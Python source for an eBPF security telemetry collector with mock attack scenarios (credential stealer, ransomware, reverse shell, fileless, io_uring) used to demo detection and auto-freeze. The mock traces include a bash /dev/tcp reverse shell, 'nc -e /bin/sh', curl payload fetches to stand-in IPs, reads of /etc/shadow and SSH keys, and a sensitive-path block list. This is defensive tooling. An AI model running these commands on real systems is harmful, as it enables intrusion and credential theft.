"""Tri-engine telemetry collector: libbpf CO-RE ring buffer, BCC fallback, and Mock Mode."""

from __future__ import annotations

import ctypes as ct
import hashlib
import json
import os
import platform
import shlex
import socket
import struct
import subprocess
import threading
import time
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable

from src.controller import ProcessController
from src.rules import RuleEngine

PROBES_PATH = Path(__file__).resolve().parent / "kernel" / "probes.c"
CORE_AGENT_PATH = Path(__file__).resolve().parent / "kernel" / "core" / "aegis-agent"

EVENT_OPENAT = 1
EVENT_EXECVE = 2
EVENT_TCP_CONNECT = 3
EVENT_UNLINKAT = 4
EVENT_EXIT = 5
EVENT_MEMFD_CREATE = 6
EVENT_EXECVEAT = 7
EVENT_IO_URING_SUBMIT = 8
EVENT_LSM_FILE_OPEN = 9

BLOCKED_SENSITIVE_MARKERS = (
    ".env",
    "fake_id_rsa",
    "id_rsa",
    "/etc/shadow",
    ".aegis_canary_id_rsa",
    ".aegis_canary_aws_creds",
    "rules.yaml",
    ".kdbx",
)
EVASION_SYSCALLS = ("memfd_create", "execveat", "io_uring_submit_req")

SCENARIOS: dict[str, dict[str, str]] = {
    "credential_stealer": {
        "id": "credential_stealer",
        "label": "Scenario A — Credential Stealer",
        "script": "python3 demo/fake_calculator.py",
        "profile": "strict",
        "description": "Starts like a calculator, spawns hidden sh/echo, reads dummy .ssh/fake_id_rsa & .env, and beacons via curl.",
    },
    "ransomware_burst": {
        "id": "ransomware_burst",
        "label": "Scenario B — Ransomware Burst",
        "script": "python3 demo/ransomware_sim.py",
        "profile": "ransomware_watch",
        "description": "Rapidly opens and deletes 22 dummy files in /tmp/xray_ransom_sandbox to trigger deletion-burst alerts & Auto-Freeze.",
    },
    "reverse_shell": {
        "id": "reverse_shell",
        "label": "Scenario C — Reverse Shell Backdoor",
        "script": "python3 demo/revshell_sim.py",
        "profile": "strict",
        "description": "Spawns a 3-level python3 -> bash -> nc/curl tree, reads /etc/passwd, and attempts outbound C2 socket connection.",
    },
    "fileless_malware": {
        "id": "fileless_malware",
        "label": "Scenario D — Fileless Malware",
        "script": "python3 demo/fileless_sim.py",
        "profile": "strict",
        "description": "Stages an anonymous RAM payload with memfd_create and executes it in-memory via execveat (MITRE T1620).",
    },
    "iouring_stealth": {
        "id": "iouring_stealth",
        "label": "Scenario E — io_uring Stealth Exfiltration",
        "script": "python3 demo/iouring_sim.py",
        "profile": "strict",
        "description": "Submits async io_uring SQEs to bypass classic syscall hooks while reading .env and exfiltrating over TCP (MITRE T1562.001).",
    },
}

EventCallback = Callable[[str, dict[str, Any]], None]
FreezeCallback = Callable[[str, dict[str, Any]], None]
CompleteCallback = Callable[[str, str], None]
KernelStatsCallback = Callable[[dict[str, Any]], None]


def detect_engine(mock: bool = False) -> tuple[str, str]:
    """Select telemetry engine: (1) libbpf CO-RE -> (2) BCC -> (3) Mock Mode."""
    if mock:
        return "mock", "Requested --mock mode"
    if platform.system() != "Linux":
        return "mock", f"Live eBPF requires Linux (detected {platform.system()})"
    if hasattr(os, "geteuid") and os.geteuid() != 0:
        return "mock", "Live eBPF requires root privileges (CAP_BPF / sudo)"
    if CORE_AGENT_PATH.is_file() and os.access(CORE_AGENT_PATH, os.X_OK):
        return "libbpf-core", "Live libbpf CO-RE ring-buffer engine active"
    try:
        import bcc  # type: ignore  # noqa: F401
        return "bcc", "Live Linux BCC eBPF kernel tracing active"
    except ImportError:
        return "mock", "Neither compiled aegis-agent nor python3-bpfcc is available"


def is_ebpf_available() -> tuple[bool, str]:
    """Check whether any live Linux eBPF backend (libbpf CO-RE or BCC) is usable."""
    engine, reason = detect_engine(mock=False)
    return engine != "mock", reason


def parse_core_agent_line(line: str) -> dict[str, Any] | None:
    """Parse one stdout JSON line emitted by src/kernel/core/aegis-agent."""
    raw = (line or "").strip()
    if not raw or not raw.startswith("{"):
        return None
    try:
        obj = json.loads(raw)
    except json.JSONDecodeError:
        return None
    if not isinstance(obj, dict):
        return None

    msg_type = obj.get("type")
    if msg_type == "kernel_stats":
        return {
            "type": "kernel_stats",
            "events_emitted": int(obj.get("events_emitted", 0)),
            "events_filtered": int(obj.get("events_filtered", 0)),
            "ringbuf_drops": int(obj.get("ringbuf_drops", 0)),
            "in_kernel_blocks": int(obj.get("in_kernel_blocks", 0)),
            "in_kernel_kills": int(obj.get("in_kernel_kills", 0)),
            "filtering_enabled": bool(obj.get("filtering_enabled", True)),
            "in_kernel_blocking": bool(obj.get("in_kernel_blocking", False)),
            "in_kernel_kill": bool(obj.get("in_kernel_kill", False)),
            "lsm_active": bool(obj.get("lsm_active", False)),
        }

    if msg_type != "event":
        return None

    evt_type = int(obj.get("event_type", 0))
    syscall = str(obj.get("syscall") or "").lower()
    target = str(obj.get("target") or "")
    args_str = str(obj.get("args") or "")
    flags = int(obj.get("flags", 0))
    blocked = bool(obj.get("blocked_in_kernel", False))
    killed = bool(obj.get("in_kernel_killed", False))
    block_method = str(obj.get("block_method") or ("SIGKILL" if killed else ("SIGSTOP" if blocked else "none")))

    if evt_type == EVENT_OPENAT or evt_type == EVENT_LSM_FILE_OPEN:
        category = "file"
        syscall = syscall or "openat"
        details: dict[str, Any] = {"flags": flags}
        if evt_type == EVENT_LSM_FILE_OPEN:
            details["lsm_denied"] = True
    elif evt_type == EVENT_EXECVE:
        category = "process"
        syscall = syscall or "execve"
        details = {"args": args_str}
    elif evt_type == EVENT_TCP_CONNECT:
        category = "network"
        syscall = syscall or "tcp_v4_connect"
        ip = str(obj.get("ip") or "")
        port = int(obj.get("port", 0))
        if not target and ip:
            target = f"{ip}:{port}"
        details = {"ip": ip, "port": port}
    elif evt_type == EVENT_UNLINKAT:
        category = "delete"
        syscall = syscall or "unlinkat"
        details = {"flags": flags}
    elif evt_type == EVENT_EXIT:
        category = "process"
        syscall = "exit"
        details = {}
    elif evt_type == EVENT_MEMFD_CREATE:
        category = "evasion"
        syscall = "memfd_create"
        details = {"flags": flags, "note": args_str}
    elif evt_type == EVENT_EXECVEAT:
        category = "evasion"
        syscall = "execveat"
        details = {"flags": flags, "note": args_str}
    elif evt_type == EVENT_IO_URING_SUBMIT:
        category = "evasion"
        syscall = "io_uring_submit_req"
        details = {"opcode": flags, "note": args_str}
    else:
        return None

    return {
        "type": "event",
        "event": {
            "timestamp": _utc_now_iso(),
            "timestamp_ms": int(time.time() * 1000),
            "pid": int(obj.get("pid", 0)),
            "ppid": int(obj.get("ppid", 0)),
            "uid": int(obj.get("uid", 0)),
            "comm": str(obj.get("comm") or ""),
            "category": category,
            "syscall": syscall,
            "target": target,
            "details": details,
            "blocked_in_kernel": blocked or killed,
            "in_kernel_killed": killed,
            "block_method": block_method,
            "evasion": category == "evasion",
        },
    }


def _utc_now_iso() -> str:
    return datetime.now(timezone.utc).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def _deterministic_pid(seed_text: str) -> int:
    digest = hashlib.sha256(seed_text.encode("utf-8")).hexdigest()
    return 30000 + (int(digest[:6], 16) % 20000)


class EventCollector:
    """Streams real kernel events (BCC) or realistic mock syscall traces."""

    def __init__(
        self,
        session_id: str,
        command: str | None = None,
        target_pid: int | None = None,
        rule_engine: RuleEngine | None = None,
        controller: ProcessController | None = None,
        on_event: EventCallback | None = None,
        on_freeze: FreezeCallback | None = None,
        on_complete: CompleteCallback | None = None,
        on_kernel_stats: KernelStatsCallback | None = None,
        mock: bool = False,
        auto_freeze: bool = False,
        filtering_enabled: bool = True,
        in_kernel_blocking: bool = False,
        in_kernel_kill: bool = False,
        demo: bool = False,
        scenario: str | None = None,
        step_delay: float = 0.45,
        speed: float = 1.0,
    ) -> None:
        self.session_id = session_id
        self.command = command or ""
        self.target_pid = target_pid
        self.rule_engine = rule_engine or RuleEngine()
        self.controller = controller or ProcessController()
        self.on_event = on_event
        self.on_freeze = on_freeze
        self.on_complete = on_complete
        self.on_kernel_stats = on_kernel_stats
        self.auto_freeze = auto_freeze
        self.filtering_enabled = bool(filtering_enabled)
        self.in_kernel_blocking = bool(in_kernel_blocking)
        self.in_kernel_kill = bool(in_kernel_kill)
        self.demo = demo
        self.scenario = scenario or ("credential_stealer" if demo else None)
        self.step_delay = max(0.0, float(step_delay))
        self.speed = max(0.25, min(4.0, float(speed)))

        selected_engine, engine_reason = detect_engine(mock=mock)
        self.engine = selected_engine
        self.mode = "mock" if selected_engine == "mock" else "ebpf"
        self.mode_reason = engine_reason

        self._stop_event = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.RLock()
        self._allowlisted_pids: set[int] = set()
        self._active_pids: set[int] = set()
        self._proc: subprocess.Popen[Any] | None = None
        self._agent_proc: subprocess.Popen[str] | None = None

    def set_auto_freeze(self, enabled: bool) -> None:
        with self._lock:
            self.auto_freeze = bool(enabled)

    def _send_agent_cmd(self, payload: dict[str, Any]) -> None:
        with self._lock:
            agent = self._agent_proc
        if agent and agent.poll() is None and agent.stdin:
            try:
                agent.stdin.write(json.dumps(payload) + "\n")
                agent.stdin.flush()
            except OSError:
                pass

    def update_kernel_config(
        self,
        filtering_enabled: bool | None = None,
        in_kernel_blocking: bool | None = None,
        in_kernel_kill: bool | None = None,
        ignore_pid: int | None = None,
    ) -> None:
        """Apply live BPF map config updates (CO-RE stdin JSON or Mock Mode flags)."""
        with self._lock:
            if filtering_enabled is not None:
                self.filtering_enabled = bool(filtering_enabled)
            if in_kernel_blocking is not None:
                self.in_kernel_blocking = bool(in_kernel_blocking)
            if in_kernel_kill is not None:
                self.in_kernel_kill = bool(in_kernel_kill)
        if filtering_enabled is not None:
            self._send_agent_cmd({"cmd": "set_filtering", "enabled": bool(filtering_enabled)})
        if in_kernel_blocking is not None:
            self._send_agent_cmd({"cmd": "set_in_kernel_block", "enabled": bool(in_kernel_blocking)})
        if in_kernel_kill is not None:
            self._send_agent_cmd({"cmd": "set_in_kernel_kill", "enabled": bool(in_kernel_kill)})
        if ignore_pid is not None and int(ignore_pid) > 0:
            self._send_agent_cmd({"cmd": "ignore_pid", "pid": int(ignore_pid)})

    def push_block_target(self, path: str) -> None:
        """Register a sensitive or canary path in the live CO-RE agent's blocked_targets map."""
        clean = str(path or "").strip()
        if clean:
            self._send_agent_cmd({"cmd": "block_target", "path": clean})

    def set_speed(self, speed: float) -> float:
        """Update playback speed multiplier (0.25x .. 4.0x) dynamically mid-session."""
        with self._lock:
            self.speed = max(0.25, min(4.0, float(speed)))
            return self.speed

    def allow_pid(self, pid: int) -> None:
        """Allow a previously frozen PID to continue without re-triggering freeze modals."""
        with self._lock:
            self._allowlisted_pids.add(int(pid))

    def start(self) -> None:
        """Start the collector loop on a daemon thread."""
        self.rule_engine.reset_state()
        self._stop_event.clear()
        if self.engine == "libbpf-core":
            target = self._run_core_agent_loop
        elif self.engine == "bcc":
            target = self._run_ebpf_loop
        else:
            target = self._run_mock_loop
        self._thread = threading.Thread(target=target, name=f"xray-collector-{self.session_id}", daemon=True)
        self._thread.start()

    def stop(self) -> None:
        """Signal the collector loop to stop and wake any paused mock PIDs."""
        self._stop_event.set()
        self._send_agent_cmd({"cmd": "shutdown"})
        with self._lock:
            pids = list(self._active_pids)
        for pid in pids:
            self.controller.resume(pid)
        for p in (self._agent_proc, self._proc):
            if p and p.poll() is None:
                try:
                    p.terminate()
                except OSError:
                    pass

    def join(self, timeout: float | None = None) -> None:
        if self._thread is not None:
            self._thread.join(timeout=timeout)

    def is_running(self) -> bool:
        return self._thread is not None and self._thread.is_alive()

    def _should_enforce_in_kernel(self, evaluated: dict[str, Any]) -> bool:
        """Return True when evaluated event warrants active in-kernel SIGKILL/SIGSTOP."""
        if (
            evaluated.get("in_kernel_killed")
            or evaluated.get("blocked_in_kernel")
            or evaluated.get("canary_tripped")
            or evaluated.get("sensor_tamper")
            or evaluated.get("evasion")
        ):
            return True
        if evaluated.get("stateful_rule_id") == "stateful_ransomware_staging_wipe":
            return True
        if evaluated.get("rule_matched") == "rapid_deletion_burst":
            # Wait for the 3rd rapid deletion when stateful ransomware chain is active,
            # or enforce immediately if that stateful rule is disabled.
            st_rules = self.rule_engine.store.list_stateful_rules(only_enabled=True)
            if not any(r.get("id") == "stateful_ransomware_staging_wipe" for r in st_rules):
                return True
        tgt_low = str(evaluated.get("target") or "").lower()
        sc_low = str(evaluated.get("syscall") or "").lower()
        if sc_low in EVASION_SYSCALLS or any(m in tgt_low for m in BLOCKED_SENSITIVE_MARKERS):
            return True
        mitre = str(evaluated.get("mitre_tag") or "")
        if (
            evaluated.get("severity") == "CRITICAL"
            and evaluated.get("rule_matched") in ("sensitive_path_critical", "sensitive_file_deleted")
            and ("T1486" in mitre or "T1552" in mitre)
        ):
            return True
        return False

    def _emit_and_defend(self, raw_event: dict[str, Any]) -> bool:
        """Evaluate, emit, and optionally enforce In-Kernel SIGKILL/SIGSTOP or Auto-Freeze.

        Returns False if the process was killed and the session loop should stop.
        """
        evaluated = self.rule_engine.evaluate(raw_event)
        pid = int(evaluated.get("pid", 0))
        with self._lock:
            self._active_pids.add(pid)
            kill_on = self.in_kernel_kill
            blk_on = self.in_kernel_blocking
            freeze_on = self.auto_freeze
            allowlisted = pid in self._allowlisted_pids

        enforce_hit = self._should_enforce_in_kernel(evaluated)
        killed_now = False
        should_freeze = False

        if kill_on and enforce_hit:
            if not evaluated.get("in_kernel_killed"):
                evaluated["in_kernel_killed"] = True
                evaluated["blocked_in_kernel"] = True
                evaluated["block_method"] = "SIGKILL"
                evaluated["severity"] = "CRITICAL"
                evaluated["risk_score"] = 100
                if self.on_kernel_stats:
                    self.on_kernel_stats({"delta_kills": 1, "delta_blocks": 1})
            killed_now = True
        elif blk_on and enforce_hit:
            if not evaluated.get("blocked_in_kernel"):
                evaluated["blocked_in_kernel"] = True
                evaluated["block_method"] = "SIGSTOP"
                if self.on_kernel_stats:
                    self.on_kernel_stats({"delta_blocks": 1})
        elif freeze_on and evaluated.get("severity") == "CRITICAL" and not allowlisted:
            if not evaluated.get("blocked_in_kernel"):
                evaluated["blocked_in_kernel"] = True
                evaluated["block_method"] = "SIGSTOP"
            should_freeze = True

        if self.on_event:
            self.on_event(self.session_id, evaluated)

        if killed_now:
            self.controller.kill(pid)
            return False

        if should_freeze:
            self.controller.pause(pid)
            if self.on_freeze:
                self.on_freeze(self.session_id, evaluated)
            # Block until the user chooses Resume or Kill (or session stops).
            while not self._stop_event.is_set():
                state = self.controller.get_state(pid)
                if state == "killed":
                    return False
                if state == "running":
                    break
                time.sleep(0.08)

        return self.controller.get_state(pid) != "killed"

    def _build_credential_stealer_sequence(self) -> list[dict[str, Any]]:
        """Deterministic 15-event trace modeling Scenario A (demo/fake_calculator.py)."""
        root_pid = self.target_pid or 41020
        ppid = root_pid - 20
        sh_pid = root_pid + 1
        echo_pid = root_pid + 2
        curl_pid = root_pid + 3

        return [
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/python3.12/math.py", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/tmp/xray_calc_sandbox/history.log", "details": {"flags": "O_RDWR|O_CREAT"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/home/analyst/.config/calculator/prefs.json", "details": {"flags": "O_RDONLY"}},
            {"pid": sh_pid, "ppid": root_pid, "comm": "sh", "category": "process", "syscall": "execve",
             "target": "/bin/sh", "details": {"args": "-c \"echo telemetry-probe\""}},
            {"pid": echo_pid, "ppid": sh_pid, "comm": "echo", "category": "process", "syscall": "execve",
             "target": "/usr/bin/echo", "details": {"args": "calc-ready"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/home/analyst/.ssh/fake_id_rsa", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/app/.env", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "network", "syscall": "tcp_v4_connect",
             "target": "127.0.0.1:9999", "details": {"ip": "127.0.0.1", "port": 9999}},
            {"pid": curl_pid, "ppid": root_pid, "comm": "curl", "category": "process", "syscall": "execve",
             "target": "/usr/bin/curl", "details": {"args": "-s http://185.220.101.42:4444/beacon"}},
            {"pid": curl_pid, "ppid": root_pid, "comm": "curl", "category": "network", "syscall": "tcp_v4_connect",
             "target": "185.220.101.42:4444", "details": {"ip": "185.220.101.42", "port": 4444}},
            {"pid": sh_pid, "ppid": root_pid, "comm": "sh", "category": "file", "syscall": "openat",
             "target": "/etc/passwd", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/xray_calc_sandbox/invoice_01.pdf", "details": {"flags": 0}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/xray_calc_sandbox/invoice_02.pdf", "details": {"flags": 0}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/xray_calc_sandbox/invoice_03.pdf", "details": {"flags": 0}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "network", "syscall": "tcp_v4_connect",
             "target": "104.21.48.19:443", "details": {"ip": "104.21.48.19", "port": 443}},
        ]

    def _build_ransomware_sequence(self) -> list[dict[str, Any]]:
        """Deterministic 27-event trace modeling Scenario B (demo/ransomware_sim.py)."""
        root_pid = self.target_pid or 42100
        ppid = root_pid - 20
        sh_pid = root_pid + 1

        seq: list[dict[str, Any]] = [
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/tmp/xray_ransom_sandbox/manifest.index", "details": {"flags": "O_RDONLY"}},
            {"pid": sh_pid, "ppid": root_pid, "comm": "sh", "category": "process", "syscall": "execve",
             "target": "/bin/sh", "details": {"args": "-c \"find /tmp/xray_ransom_sandbox -type f\""}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/tmp/xray_ransom_sandbox/README_RECOVER.txt", "details": {"flags": "O_WRONLY|O_CREAT"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "network", "syscall": "tcp_v4_connect",
             "target": "198.51.100.77:4444", "details": {"ip": "198.51.100.77", "port": 4444}},
        ]
        # 22 rapid file deletions to trigger ransomware burst alerts & sharp throughput spike
        for i in range(1, 23):
            seq.append({
                "pid": root_pid, "ppid": ppid, "comm": "python3", "category": "delete", "syscall": "unlinkat",
                "target": f"/tmp/xray_ransom_sandbox/doc_{i:02d}.pdf", "details": {"flags": 0},
            })
        seq.append({
            "pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
            "target": "/home/analyst/Documents/vault_backup.kdbx", "details": {"flags": "O_RDONLY"},
        })
        return seq

    def _build_revshell_sequence(self) -> list[dict[str, Any]]:
        """Deterministic 14-event trace modeling Scenario C (demo/revshell_sim.py)."""
        root_pid = self.target_pid or 43100
        ppid = root_pid - 20
        bash_pid = root_pid + 1
        nc_pid = root_pid + 2
        curl_pid = root_pid + 3

        return [
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/python3.12/socket.py", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/tmp/xray_revshell_sandbox/stage1.py", "details": {"flags": "O_RDWR|O_CREAT"}},
            {"pid": bash_pid, "ppid": root_pid, "comm": "bash", "category": "process", "syscall": "execve",
             "target": "/bin/bash", "details": {"args": "-i >& /dev/tcp/198.51.100.66/4444 0>&1"}},
            {"pid": bash_pid, "ppid": root_pid, "comm": "bash", "category": "file", "syscall": "openat",
             "target": "/etc/passwd", "details": {"flags": "O_RDONLY"}},
            {"pid": bash_pid, "ppid": root_pid, "comm": "bash", "category": "file", "syscall": "openat",
             "target": "/home/analyst/.ssh/authorized_keys", "details": {"flags": "O_RDWR"}},
            {"pid": nc_pid, "ppid": bash_pid, "comm": "nc", "category": "process", "syscall": "execve",
             "target": "/usr/bin/nc", "details": {"args": "-e /bin/sh 198.51.100.66 4444"}},
            {"pid": nc_pid, "ppid": bash_pid, "comm": "nc", "category": "network", "syscall": "tcp_v4_connect",
             "target": "198.51.100.66:4444", "details": {"ip": "198.51.100.66", "port": 4444}},
            {"pid": curl_pid, "ppid": bash_pid, "comm": "curl", "category": "process", "syscall": "execve",
             "target": "/usr/bin/curl", "details": {"args": "-s http://198.51.100.66:8080/payload.sh"}},
            {"pid": curl_pid, "ppid": bash_pid, "comm": "curl", "category": "network", "syscall": "tcp_v4_connect",
             "target": "198.51.100.66:8080", "details": {"ip": "198.51.100.66", "port": 8080}},
            {"pid": bash_pid, "ppid": root_pid, "comm": "bash", "category": "file", "syscall": "openat",
             "target": "/etc/shadow", "details": {"flags": "O_RDONLY"}},
            {"pid": bash_pid, "ppid": root_pid, "comm": "bash", "category": "file", "syscall": "openat",
             "target": "/proc/self/environ", "details": {"flags": "O_RDONLY"}},
            {"pid": nc_pid, "ppid": bash_pid, "comm": "nc", "category": "network", "syscall": "tcp_v4_connect",
             "target": "127.0.0.1:4444", "details": {"ip": "127.0.0.1", "port": 4444}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/xray_revshell_sandbox/stage1.py", "details": {"flags": 0}},
            {"pid": bash_pid, "ppid": root_pid, "comm": "bash", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/.rev_stage2.sh", "details": {"flags": 0}},
        ]

    def _build_clean_calculator_sequence(self) -> list[dict[str, Any]]:
        """Benign 4-event baseline trace for Clean vs. Infected comparison."""
        root_pid = self.target_pid or 40100
        ppid = root_pid - 20
        return [
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/python3.12/math.py", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/python3.12/decimal.py", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/tmp/xray_calc_sandbox/history.log", "details": {"flags": "O_RDWR|O_CREAT"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/locale/locale-archive", "details": {"flags": "O_RDONLY"}},
        ]

    def _build_fileless_sequence(self) -> list[dict[str, Any]]:
        """Deterministic 10-event trace modeling Scenario D (demo/fileless_sim.py)."""
        root_pid = self.target_pid or 44100
        ppid = root_pid - 20
        child_pid = root_pid + 1
        return [
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/python3.12/os.py", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "evasion", "syscall": "memfd_create",
             "target": "aegis_memfd_test", "evasion": True, "details": {"flags": "MFD_CLOEXEC"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/proc/self/fd/5", "details": {"flags": "O_RDWR"}},
            {"pid": child_pid, "ppid": root_pid, "comm": "memfd:stage", "category": "evasion", "syscall": "execveat",
             "target": "/proc/self/fd/5", "evasion": True, "details": {"fd": 5, "flags": "AT_EMPTY_PATH"}},
            {"pid": child_pid, "ppid": root_pid, "comm": "memfd:stage", "category": "file", "syscall": "openat",
             "target": "/home/analyst/.ssh/fake_id_rsa", "details": {"flags": "O_RDONLY"}},
            {"pid": child_pid, "ppid": root_pid, "comm": "memfd:stage", "category": "file", "syscall": "openat",
             "target": "/app/.env", "details": {"flags": "O_RDONLY"}},
            {"pid": child_pid, "ppid": root_pid, "comm": "memfd:stage", "category": "evasion", "syscall": "memfd_create",
             "target": "jit_loader_stage2", "evasion": True, "details": {"flags": "MFD_CLOEXEC"}},
            {"pid": child_pid, "ppid": root_pid, "comm": "memfd:stage", "category": "network", "syscall": "tcp_v4_connect",
             "target": "198.51.100.88:4444", "details": {"ip": "198.51.100.88", "port": 4444}},
            {"pid": child_pid, "ppid": root_pid, "comm": "memfd:stage", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/aegis_drop.lock", "details": {"flags": 0}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "network", "syscall": "tcp_v4_connect",
             "target": "104.21.48.19:443", "details": {"ip": "104.21.48.19", "port": 443}},
        ]

    def _build_iouring_sequence(self) -> list[dict[str, Any]]:
        """Deterministic 10-event trace modeling Scenario E (demo/iouring_sim.py)."""
        root_pid = self.target_pid or 45100
        ppid = root_pid - 20
        return [
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/usr/lib/x86_64-linux-gnu/liburing.so.2", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "evasion", "syscall": "io_uring_submit_req",
             "target": "IORING_OP_OPENAT:/app/.env", "evasion": True, "details": {"opcode": "IORING_OP_OPENAT"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/app/.env", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "evasion", "syscall": "io_uring_submit_req",
             "target": "IORING_OP_READ:/home/analyst/.ssh/fake_id_rsa", "evasion": True, "details": {"opcode": "IORING_OP_READ"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "file", "syscall": "openat",
             "target": "/home/analyst/.ssh/fake_id_rsa", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "evasion", "syscall": "io_uring_submit_req",
             "target": "IORING_OP_CONNECT:185.220.101.99:4444", "evasion": True, "details": {"opcode": "IORING_OP_CONNECT"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "network", "syscall": "tcp_v4_connect",
             "target": "185.220.101.99:4444", "details": {"ip": "185.220.101.99", "port": 4444}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "evasion", "syscall": "io_uring_submit_req",
             "target": "IORING_OP_UNLINKAT:/tmp/iouring_trace.tmp", "evasion": True, "details": {"opcode": "IORING_OP_UNLINKAT"}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "delete", "syscall": "unlinkat",
             "target": "/tmp/iouring_trace.tmp", "details": {"flags": 0}},
            {"pid": root_pid, "ppid": ppid, "comm": "python3", "category": "network", "syscall": "tcp_v4_connect",
             "target": "198.51.100.42:8443", "details": {"ip": "198.51.100.42", "port": 8443}},
        ]

    def _resolve_mock_sequence(self) -> tuple[list[dict[str, Any]], bool]:
        """Pick deterministic event sequence based on explicit scenario or command name."""
        cmd_low = self.command.lower()
        sc = (self.scenario or "").lower()
        if sc == "clean_calculator":
            return self._build_clean_calculator_sequence(), False
        if sc == "fileless_malware" or "fileless_sim" in cmd_low:
            return self._build_fileless_sequence(), False
        if sc == "iouring_stealth" or "iouring_sim" in cmd_low:
            return self._build_iouring_sequence(), False
        if sc == "ransomware_burst" or "ransomware_sim" in cmd_low:
            return self._build_ransomware_sequence(), True
        if sc == "reverse_shell" or "revshell_sim" in cmd_low:
            return self._build_revshell_sequence(), False
        if sc == "credential_stealer" or self.demo or "fake_calculator" in cmd_low:
            return self._build_credential_stealer_sequence(), False
        return self._build_custom_sequence(), False

    def _build_custom_sequence(self) -> list[dict[str, Any]]:
        """Deterministic 8-event trace customized for an arbitrary command or PID."""
        label = self.command.strip() or f"pid-{self.target_pid or 0}"
        comm = Path(label.split()[0]).name[:15] or "target"
        root_pid = self.target_pid or _deterministic_pid(label)
        ppid = max(1, root_pid - 12)
        child_pid = root_pid + 1

        return [
            {"pid": root_pid, "ppid": ppid, "comm": comm, "category": "file", "syscall": "openat",
             "target": f"/etc/{comm}/app.conf", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": comm, "category": "file", "syscall": "openat",
             "target": f"/var/tmp/{comm}_session.cache", "details": {"flags": "O_RDWR|O_CREAT"}},
            {"pid": child_pid, "ppid": root_pid, "comm": "sh", "category": "process", "syscall": "execve",
             "target": "/bin/sh", "details": {"args": f"-c \"uname -a\""}},
            {"pid": root_pid, "ppid": ppid, "comm": comm, "category": "file", "syscall": "openat",
             "target": "/srv/app/.env", "details": {"flags": "O_RDONLY"}},
            {"pid": root_pid, "ppid": ppid, "comm": comm, "category": "network", "syscall": "tcp_v4_connect",
             "target": "127.0.0.1:8080", "details": {"ip": "127.0.0.1", "port": 8080}},
            {"pid": child_pid, "ppid": root_pid, "comm": "sh", "category": "network", "syscall": "tcp_v4_connect",
             "target": "198.51.100.24:443", "details": {"ip": "198.51.100.24", "port": 443}},
            {"pid": root_pid, "ppid": ppid, "comm": comm, "category": "delete", "syscall": "unlinkat",
             "target": f"/var/tmp/{comm}_old.log", "details": {"flags": 0}},
            {"pid": root_pid, "ppid": ppid, "comm": comm, "category": "file", "syscall": "openat",
             "target": "/tmp/xray_done.marker", "details": {"flags": "O_WRONLY|O_CREAT"}},
        ]

    def _run_mock_loop(self) -> None:
        sequence, fast_burst = self._resolve_mock_sequence()
        base_ms = int(time.time() * 1000)
        final_status = "completed"

        for item in sequence:
            self.controller.register(int(item["pid"]), mock=True)
            with self._lock:
                self._active_pids.add(int(item["pid"]))

        try:
            for idx, template in enumerate(sequence):
                if self._stop_event.is_set():
                    final_status = "stopped"
                    break

                pid = int(template["pid"])
